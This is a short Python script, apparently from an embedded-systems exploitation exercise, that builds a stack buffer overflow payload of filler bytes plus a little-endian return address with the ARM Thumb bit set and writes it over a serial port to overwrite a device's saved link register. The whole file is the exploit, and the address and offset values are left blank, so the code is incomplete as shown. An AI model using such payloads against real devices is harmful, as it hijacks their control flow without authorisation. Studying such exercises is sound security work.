import serial, struct, time

PORT = '/dev/ttyACM0'
ALA  =           # ala 位址 | Thumb bit
OFFSET =                 # buf[0] 到 saved LR

payload = b'A' * OFFSET + struct.pack('<I', ALA)
print("payload:", payload.hex(), f"({len(payload)} bytes)")

with serial.Serial(PORT, timeout=0.5) as p:
    time.sleep(0.2)
    p.write(payload)       # 一次送完 24 bytes
    time.sleep(0.3)
    print(p.read(200).decode(errors='replace'))
